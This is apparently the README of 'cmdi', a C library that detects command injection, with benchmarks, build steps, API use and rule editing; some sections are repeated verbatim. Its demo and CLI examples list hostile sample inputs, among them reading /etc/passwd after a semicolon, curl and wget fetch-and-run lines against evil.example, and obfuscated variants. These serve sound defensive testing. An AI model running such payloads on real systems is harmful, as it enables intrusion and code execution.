# cmdi — 高性能命令注入检测引擎（V4.1.0，规则即代码）

[![CI](https://github.com/lnanyue/cmdi/actions/workflows/ci.yml/badge.svg)](https://github.com/lnanyue/cmdi/actions/workflows/ci.yml)

`cmdi` 是一个纯 C11 的命令注入检测引擎：输入**单条待检查文本**（参数值、脚本片段或命令串），输出风险分、等级、命中原因与语法诊断位图。

**本仓库只做引擎**：不包含 HTTP 协议解析、WAF 适配层、HTTP 检测服务或压测工具；请求取参、URL/JSON/Unicode 解码、分块/压缩处理等均由调用方（WAF/网关/应用）完成。

**规则即代码**：437 条命令规则表与评分配置（权重 LUT、类别邻接矩阵、特性位、评分参数）直接以 C 源码表项编译进引擎库（`src/cmdi_rules_data.c`），不维护 YAML，也不生成/加载二进制规则包；调整规则就是改 C 源码表项并重新编译。

## 1. 结论速览（实测）

| 项目 | 结果 |
| :--- | :--- |
| 原始方案对照（292 条语料，阈值 60） | 原文 demo：TPR **40.6%** / FPR **3.3%** / 1 例死循环 → 当前引擎：TPR **100%（170/170）** / FPR **0.0%（0/122）** / 0 死循环 |
| 困难正常样本（90 条：代码/SQL/日志/URL/中文等） | 误报 **0/90（0.0%）**（`corpus/benign_hard.tsv`） |
| 语法/方言对抗（35 条全恶意） | 命中 **35/35（100%）**（保留字/赋值/子壳/ANSI-C 八进制/变量拼接/cmd 方言/`-enc` 载荷解码递归） |
| 内存 / 延迟 | 规则表 `437 × 24 B = 10,488 B`（10.24 KiB，编译进 `.rodata`）；平均 **~0.47 µs/eval**（`-O2`，混合长度语料，单线程；热路径零 `malloc`、无锁） |
| 健壮性 | ASan/UBSan 全语料 + 30 万随机输入 + libFuzzer 覆盖率引导 fuzz（CI/夜间）通过；自测 **61 条正例**通过 |
| 可维护性 | 258 个 C 函数，**圈复杂度全部 ≤ 16**（`CC>16` 0 个，均值 6.48，最高 16；lizard 统计 `src demo examples`） |
| **职责边界** | 引擎库 `libcmdi`（parser + engine + classify/decode + 编译进库的规则表）只做命令串检查，零协议依赖、零 IO、热路径零分配；共享库仅导出 **8 个** `CMDI_API` 符号（极简判定 + 完整诊断 + 可观测统计） |

> 评测为**自建、单标注**语料，用于证明相对原文的修复有效性与缺陷敏感度，不替代上线前用真实流量负样本做的阈值再校准（详见 `AUDIT.md` §3 局限）。

## 2. 分层与目录

| 职责 | 位置 | 说明 |
| :--- | :--- | :--- |
| 公共 API | `include/cmdi.h` | 极简判定 `cmdi_check`、完整诊断 `cmdi_eval`、统计 `cmdi_stats`、信息/版本（8 个导出符号）；结果结构含 `syntax` 诊断位图 |
| 文法解析器 | `src/cmdi_parser.c` + `src/cmdi_parser.h` | 手写词法状态机 + 递归下降（`script → list → pipeline → simple`）；只产出语义回调事件，不计分、不感知规则、零 malloc |
| 检测引擎 | `src/cmdi_engine.c` + `src/cmdi_classify.c` + `src/cmdi_decode.c`（私有契约 `src/cmdi_eval.h`） | 求值状态机/评分、词级分类与判据、混淆解码（base64/UTF-16LE/反斜杠转义/元字符扫）；不读文件、不 `malloc` |
| **规则即代码** | `src/cmdi_rules_data.c` + `src/cmdi_rules.c` | 437 条规则表与评分配置（C 表项）+ 按命令名二分查表；随引擎库编译 |
| 命令行工具 | `src/cmdi_cli.c` | 独立可执行（仅链接 `libcmdi.a`）；自测/信息/单条/批量/基准/fuzz |
| **演示程序** | `demo/cmdi_demo.c` | 仅依赖公共 API：内置演示用例、交互模式、单条、批量（`make demo`） |
| 最小集成示例 | `examples/quickstart.c` | 约 40 行 C 代码展示“求值 → 阈值判定”（`make example`） |
| 测试数据 | `tests/selftest.tsv` | 61 条自测用例（`kind=eval`，运行期读取） |
| 评测/工具 | `tools/`、`baseline/`、`corpus/`、`results/` | 语料生成、基线对照评测与结果 |

```
cmdi/
├── include/cmdi.h           # 引擎公共 API
├── src/                     # 引擎库源码（parser/engine/classify/decode/rules）+ CLI
├── demo/cmdi_demo.c         # 演示程序（make demo）
├── fuzz/fuzz_eval.c         # libFuzzer 入口（make fuzz）
├── packaging/homebrew/      # Homebrew formula（自建 tap 用）
├── fuzz/fuzz_eval.c         # libFuzzer 入口（make fuzz）
├── packaging/homebrew/      # Homebrew formula（自建 tap 用）
├── examples/quickstart.c    # 最小集成示例（make example）
├── tests/selftest.tsv       # 自测用例（运行期读取）
├── tools/                   # make_corpus.py、eval.py、extract_baseline.py
├── baseline/                # 原文代码（仅用于对照评测）
├── corpus/                  # 标注语料（corpus.tsv / syntax_adv.tsv / benign_hard.tsv）
├── results/                 # make eval 产物（metrics.json / report.md；不入库，CI 门禁消费）
├── AUDIT.md ASSESSMENT.md ROADMAP.md CONTRIBUTING.md SECURITY.md
├── CMakeLists.txt cmake/    # CMake 构建（find_package(cmdi) / FetchContent）
├── packaging/homebrew/      # Homebrew formula
├── LICENSE Makefile
```

## 3. 快速开始

```bash
make all            # 生成 libcmdi.a/.dylib（引擎，含编译进库的规则表）+ build/cmdi（CLI）
make demo           # 编译并运行演示程序 demo/cmdi_demo.c（内置 10 条用例）
make test           # CLI --selftest（61）+ --info + demo 冒烟
make eval           # 基线对照 + 语法对抗 + 困难正常样本评测，刷新 results/
make gate           # 质量门禁：圈复杂度 <= 16 + 评测指标断言（CI 同款）
make example        # 编译并运行最小集成示例 examples/quickstart.c
make asan           # ASan/UBSan：自测 + 全语料 + 30 万 fuzz
make install        # 安装引擎库/共享库/cmdi.h/pkg-config/CLI/自测用例（PREFIX 可配）
make clean
```

CLI：

```bash
./build/cmdi --version                    # cmdi 4.1.0 (api 6)
./build/cmdi --info                       # 引擎信息（版本/规则数/规则表大小）
./build/cmdi --selftest                   # 自测（用例取自 $CMDI_SELFTEST_TSV 或 tests/selftest.tsv）
./build/cmdi -e '127.0.0.1; cat /etc/passwd'   # 单条评估（支持 \n \t \\ 转义）
./build/cmdi -f corpus/corpus.tsv         # 批量：label tech score level reason cmd
./build/cmdi -b corpus/corpus.tsv 300000  # 延迟基准
./build/cmdi --fuzz 300000                # 随机输入模糊测试
```

## 4. Demo（`demo/cmdi_demo.c`）

演示程序只使用公共 API（`include/cmdi.h`），按 **60 告警 / 100 拦截** 给出 ALLOW/WARN/BLOCK 判定并展示 `level / score / cmd / reason / syntax`；输出为终端着色（非 tty 自动关闭）。

```bash
make demo                                    # 内置 10 条用例（恶意/混淆/正常对照）
./build/cmdi_demo                            # 同上
./build/cmdi_demo -i                         # 交互模式，每行一条，:q 退出
echo 'curl http://evil.example/x.sh | sh' | ./build/cmdi_demo -i
./build/cmdi_demo -e '127.0.0.1; cat /etc/passwd'
./build/cmdi_demo -f payloads.txt            # 每行一条，# 开头跳过
```

内置用例输出示例：

```
cmdi demo | engine 4.1.0 | api 6 | rules 437 (disabled 0)

[PASS] BLOCK HIGH     score=125 cmd=cat        reason=CMD_ARG_MATRIX_MATCH         syn=- | 127.0.0.1; cat /etc/passwd
[PASS] BLOCK HIGH     score=125 cmd=cat        reason=CMD_ARG_MATRIX_MATCH         syn=ANSI_DECODE | $'\143\141\164' /etc/passwd
[PASS] BLOCK CRITICAL score=165 cmd=sh         reason=ADJACENCY_CHAIN_MATCH        syn=BASE64 | echo aWQ= | base64 -d | sh
[PASS] BLOCK HIGH     score=125 cmd=cat        reason=CMD_ARG_MATRIX_MATCH         syn=VAR_SPLICE | c${x}at /etc/passwd
[PASS] BLOCK HIGH     score=110 cmd=wget       reason=SEMANTIC_DOWNLOAD_LAND       syn=- | wget http://evil.example/x -O /tmp/x
[PASS] WARN  MEDIUM   score=85  cmd=whoami     reason=CMD_ARG_MATRIX_MATCH         syn=- | whoami
[PASS] WARN  MEDIUM   score=85  cmd=whoami     reason=CMD_ARG_MATRIX_MATCH         syn=- | 127.0.0.1;wh``oami
[PASS] ALLOW LOW      score=45  cmd=cat        reason=CMD_ARG_MATRIX_MATCH         syn=- | sudo cat /etc/hosts
[PASS] ALLOW LOW      score=58  cmd=curl       reason=CMD_ARG_MATRIX_MATCH         syn=- | curl http://cdn.example/logo.png
[PASS] ALLOW LOW      score=33  cmd=python     reason=CMD_ARG_MATRIX_MATCH         syn=- | python -c "print('hello')"

10/10 cases passed | avg ~370 ns/eval
```

## 5. 输出判级

| 等级 | score | 建议动作 |
| :--- | :--- | :--- |
| `NONE` | 0 | 放行 |
| `LOW` | 1–59 | 记录特征，不拦截（`; cat`/`; ls` 等弱信号落在此档） |
| `MEDIUM` | 60–99 | 告警 / 可选拦截（**默认告警阈值**） |
| `HIGH` | 100–149 | 拦截 |
| `CRITICAL` | ≥150，或 ≥100 且带混淆标记 | 拦截 + 重点审计 |

`reason`：`CMD_ARG_MATRIX_MATCH`、`ADJACENCY_CHAIN_MATCH`、`NESTED_SCRIPT_CHAIN`、`NESTED_SCRIPT_DEPTH_LIMIT`、`REDIRECT_SENSITIVE_PATH`、`ESCAPED_OBFUSCATED_UNKNOWN_CMD`、`VARIABLE_COMMAND`、`ENCODED_POWERSHELL_COMMAND`、`DECODED_ENCODED_COMMAND`、`SUBSHELL_DEPTH_OVERFLOW`、`QUOTE_BREAKOUT_CONTEXT`、`CODE_EXEC_SINK`、`UNKNOWN_CMD_SENSITIVE_ARG`、`UNKNOWN_CMD_STANDALONE_ARG`、`UNKNOWN_CMD_SCRIPT_ARG`、`ESCAPE_DECODED_COMMAND`、`HERESTRING_SCRIPT`、`HEREDOC_SCRIPT`、`QUOTED_SHELL_STRING`、`SEMANTIC_DOWNLOAD_LAND`、`SEMANTIC_DOWNLOAD_EXEC_LAND`、`SEMANTIC_DOWNLOAD_SYS_TARGET`、`PIPE_LITERAL_SCRIPT`。

`syntax`（`CMDI_SYN_*`，诊断位图，不直接决定分值）：`KEYWORD`、`ASSIGN`、`ANSI_DECODE`、`VAR_SPLICE`、`VAR_CMD`、`WIN_VAR`、`BASE64`、`DECODE_DEPTH`、`UNKNOWN_CMD`、`ESCAPE_DECODE`、`VAR_EXPAND`、`HEX_DECODE`。

## 6. 集成方式

**边界契约**：`libcmdi` 的输入是**单条待检查文本**（通常由调用方提取并完成归一化解码的参数值/命令串），输出风险分与原因；HTTP 请求解析、取参、URL/JSON/Unicode/压缩解码、业务白名单均属调用方职责。规则表编译在库内，无初始化加载步骤。

```c
#include <cmdi.h>   /* 编译链接 build/libcmdi.a 或 -lcmdi */

int app_check(const char *value, size_t len) {
    int lvl = cmdi_check(value, len);  /* 只关心等级：0 无风险 / 2 告警 / 3,4 拦截，~0.47 µs */
    return (lvl >= 3) ? 2 : (lvl == 2) ? 1 : 0;
}
```

完整可运行示例见 `examples/quickstart.c`（`make example`）与 `demo/cmdi_demo.c`（`make demo`）。

```bash
# 方式 A：静态库（最简单，无运行期依赖）
cc -std=c11 -Iinclude examples/quickstart.c build/libcmdi.a -o quickstart
./quickstart

# 方式 B：安装后使用 pkg-config（make install PREFIX=... 生成 cmdi.pc；macOS 动态库需 rpath）
cc -std=c11 $(pkg-config --cflags cmdi) examples/quickstart.c \
   $(pkg-config --libs cmdi) -Wl,-rpath,$PREFIX/lib -o quickstart
```

- **阈值策略**：引擎只返回 `score` / `level`，不内置放行/拦截动作；调用方按业务风险选定阈值（默认口径 `>=60` 告警、`>=100` 拦截）。
- **线程安全**：规则表与配置为只读常量；`cmdi_eval` 不分配堆内存，可任意并发调用。
- **规则升级**：规则即代码，随引擎库一起编译发布（无独立规则文件与热加载）；如需多套规则，由调用方在构建期选择/裁剪 `cmdi_rules_data.c`。
- **输入约定**：由调用方完成一次归一化解码（URL/表单 `%XX`、`+`→空格 → UTF-8），显式传 `len`，不依赖 `\0` 结尾；建议对超长参数（>8 KB）做上层限制或采样；API 文档示例类字段可按参数名/Content-Type 放行。
- **共享库导出**：8 个符号 = 极简判定 `cmdi_check` + 完整诊断 `cmdi_eval` + 可观测 `cmdi_stats`/`cmdi_stats_reset` + 信息/名称 `cmdi_info`/`cmdi_level_name`/`cmdi_version`/`cmdi_api_version`（`-fvisibility=hidden` + Linux version script 双重锁定，`make exports` 可验）。
- **可观测性**：进程内无锁原子计数（relaxed，无锁、无 malloc，任意线程并发）——`cmdi_stats_t { evals, levels[5], obfuscated }`，`cmdi_stats()` 快照 / `cmdi_stats_reset()` 清零；CLI 批量/基准/fuzz 结束与 demo/quickstart 均打印统计。
- **平台支持**：CI 覆盖 Linux x86_64/aarch64 与 macOS arm64；Windows/MSVC 不支持（依赖 POSIX `isatty`/`clock_gettime`）。

### 6.1 CMake

```bash
cmake -S . -B build-cmake -DCMAKE_BUILD_TYPE=Release
cmake --build build-cmake
ctest --test-dir build-cmake
cmake --install build-cmake --prefix /usr/local   # 头文件/静态+动态库/CLI/CMake 包
```

集成方（`find_package`）：

```cmake
find_package(cmdi 4.0 REQUIRED)
target_link_libraries(app PRIVATE cmdi::cmdi)          # 或 cmdi::cmdi_shared
```

或 `FetchContent`：

```cmake
include(FetchContent)
FetchContent_Declare(cmdi
    URL https://github.com/lnanyue/cmdi/archive/refs/tags/v4.0.0.tar.gz)
FetchContent_MakeAvailable(cmdi)
target_link_libraries(app PRIVATE cmdi)
```

### 6.2 Homebrew（自建 tap）

formula 模板在 `packaging/homebrew/cmdi.rb`（源码构建 + 自测）。使用前需建一个 tap 仓库
（如 `lnanyue/homebrew-cmdi`，把 formula 放到 `Formula/cmdi.rb`），然后：

```bash
brew tap lnanyue/cmdi https://github.com/lnanyue/homebrew-cmdi
brew install cmdi
cmdi --version
```

发新版本时更新 formula 的 `url`（tag）与 `sha256`（`curl -sL <tag>.tar.gz | shasum -a 256`）。

### 6.1 CMake

```bash
cmake -S . -B build-cmake -DCMAKE_BUILD_TYPE=Release
cmake --build build-cmake
ctest --test-dir build-cmake
cmake --install build-cmake --prefix /usr/local   # 头文件/静态+动态库/CLI/CMake 包
```

集成方（`find_package`）：

```cmake
find_package(cmdi 4.0 REQUIRED)
target_link_libraries(app PRIVATE cmdi::cmdi)          # 或 cmdi::cmdi_shared
```

或 `FetchContent`：

```cmake
include(FetchContent)
FetchContent_Declare(cmdi
    URL https://github.com/lnanyue/cmdi/archive/refs/tags/v4.0.0.tar.gz)
FetchContent_MakeAvailable(cmdi)
target_link_libraries(app PRIVATE cmdi)
```

### 6.2 Homebrew（自建 tap）

formula 模板在 `packaging/homebrew/cmdi.rb`（源码构建 + 自测）。使用前需建一个 tap 仓库
（如 `lnanyue/homebrew-cmdi`，把 formula 放到 `Formula/cmdi.rb`），然后：

```bash
brew tap lnanyue/cmdi https://github.com/lnanyue/homebrew-cmdi
brew install cmdi
cmdi --version
```

发新版本时更新 formula 的 `url`（tag）与 `sha256`（`curl -sL <tag>.tar.gz | shasum -a 256`）。

## 7. 规则即代码（修改规则）

规则表在 `src/cmdi_rules_data.c`，按命令名字典序升序排列（供二分查找），每条规则一行：

```c
/* R(命令名, 基础分, 类别)                                  无参数档位规则 */
/* RW(命令名, 基础分, 类别, [ARG_*] = 档位, ...)             带参数档位规则 */
R("id", 80, CAT_QUERY),
RW("cat", 35, CAT_FILE_READ, [ARG_PATH_SYS] = 3, [ARG_OPT_EXEC] = 1),
```

| 字段 | 取值 | 说明 |
| :--- | :--- | :--- |
| 命令名 | 小写 ASCII，≤63 字符，全表唯一 | 表必须保持字典序升序，否则查表失败 |
| 基础分 | 0..100 | 无前置分隔符的首命令按 `1/4` 折扣（整段即裸侦察命令的豁免见引擎） |
| 类别 | `CAT_*`（见 `src/cmdi_internal.h`） | 决定邻接链加分与命令能力（下载/落地/执行/解码/破坏） |
| 参数档位 | `[ARG_PLAIN/PATH_SYS/OPT_EXEC/URL_IP/VAR_EXP/GLOB/PATH_TMP] = 1|2|3` | 同一命令取最高档，不累加；档位加分见 `weight_lut` |

评分配置同样在 `cmdi_rules_data.c` 的 `cmdi_cfg` 中：`feat_flags`、`weight_lut[4]`、`adj_matrix[16][16]`、`obf_unknown_cmd`、`redirect_base`、`encoded_score`、`decode_max_depth`。

**启用/禁用开关**（文件顶部 `cmdi_disabled_rules`）：把要禁用的命令名加入列表（小写全名精确匹配），重新编译生效；`cmdi --info` 会显示 `disabled=N`：

```c
const char *const cmdi_disabled_rules[] = {
    "wget",   /* 禁用 wget 规则 */
};
```

语义：被禁用的命令**不再按已收录规则计分**（基础分/邻接链/参数档位全部失效），但仍落入"未知命令"逻辑——在已执行上下文 + 敏感实参证据下给低分（如 `; wget http://x`→65，`wget http://x`→28），避免"禁用一条规则就把高危 payload 变成 0 分"。默认为空表（全启用）。

修改流程：编辑 `src/cmdi_rules_data.c` → `make all` → `make test && make eval`。自测用例在 `tests/selftest.tsv`（`kind=eval`，6 列 TAB 分隔，`min/max` 为期望 score 区间），改规则后按需补充/调整用例。

## 8. 已知残余面

V3 已覆盖：八进制 ANSI-C（`$'\143\141\164'`）、变量拼命令名（`c${x}at`）、`-enc` base64/UTF-16LE 载荷解码递归、Windows `%var%`/`%var:~i,j%`/`!var!`/`for /f`/`^` 转义、复合语句保留字（`if/for/while/until/case/function`）、赋值前缀与子壳/管道、未知命令敏感实参、运行期转义与 here-string/heredoc 脚本、变量常量传播、管道字面量解码链（base64/xxd/openssl/printf/内联解释器）。

仍未覆盖：URL/HTML/Unicode 归一化（由调用方完成）、PowerShell 完整语义（插值/调用运算符/子表达式仅按词法与脚本串处理）、参数名与上下文策略、单 Token >511 B 仅保留前缀查表；规则表外命令仅带普通 URL 时不单独计分；`here-doc` 仅处理“重定向目标位于行尾”形态；`printf/echo -e` 反斜杠构造仅解码 `\xHH`、`\NNN`、`\uHHHH(ASCII)`。完整清单与理由见 `AUDIT.md` §5–§6。

## 9. 版本与变更记录

- **V4.1.0（2027-01-01）**：规则启用/禁用开关 + 极简接口与可观测——新增 `cmdi_check()`（只返回 0..4 风险等级）与 `cmdi_stats()`/`cmdi_stats_reset()`（无锁原子计数：总调用/分档命中/混淆命中）；CLI/demo/quickstart 输出引擎统计；导出符号 5 → 8（新增均为增量，ABI 兼容）。另有规则启用/禁用开关——`cmdi_rules_data.c` 顶部 `cmdi_disabled_rules` 列表（编译期开关），禁用命令退化为"未知命令"逻辑；`cmdi_minfo_t` 新增 `disabled_count`（API 版本 6，版本 4.1.0）；CLI `--info` 与 demo 头部显示禁用数。
- **V4.0.0（2027-01-01）**：**规则即代码**——移除 YAML 规则源与二进制规则包（`rules/rules.yaml`、`rules/cmdi_rules.blob`、`tools/rulec.py`、运行期加载器 `src/cmdi_ruleset.c`），437 条命令规则表与评分配置改为 C 表项 `src/cmdi_rules_data.c` + 二分查表 `src/cmdi_rules.c` 直接编译进引擎库；公共 API 收敛为 5 个符号（`cmdi_eval` 不再接收规则集句柄，移除加载/释放/状态码接口，API 版本 5）；CLI 移除 `-r`，自测用例迁移至 `tests/selftest.tsv`（61 条 eval，移除 7 条 blob 完整性用例）。
- **V3.6.0（2027-01-01）**：仓库收敛为**只做引擎**——移除 WAF HTTP 适配层（`waf/`、`include/cmdi_http.h`）、检测服务（`service/`）及 HTTP 基准；CLI 移除 `--http`/`--fuzz-http`；新增 `demo/cmdi_demo.c`（`make demo`）；引擎 API/ABI（API 4）与规则包（v3，437 条）不变。
- **V3.5.2（2027-01-01）**：全仓 C 函数圈复杂度治理（405 → 0 个超限，CCN ≤16，均值 6.45）；解析器 `LEX_TBL[256]` 查表分派、公共助手复用；修复查表后未闭合 `!` 死循环。
- **V3.5.1（2027-01-01）**：裸侦察命令（`id`/`whoami`）免独立折扣、`/tmp` 目录落地协同、管道字面量解码链扩展（`xxd -r`/`openssl`/解释器内联 base64/`printf` 格式串）。
- **V3.5.0（2026-12-27）**：流式语义事实层（`CMD_CAPS`/`FACT_*` 协同、栈上变量常量传播、管道字面量传递）。
- **V3.4.x（2026-12-26）**：职责边界收敛、未知命令敏感实参、脚本参数递归、引号逃逸重扫、`CODE_EXEC_SINK`。
- **V3.3 及更早**：文法解析（Stage A）、规则包 v3、基线对照评测（Stage B）、共享库/安装工程化。
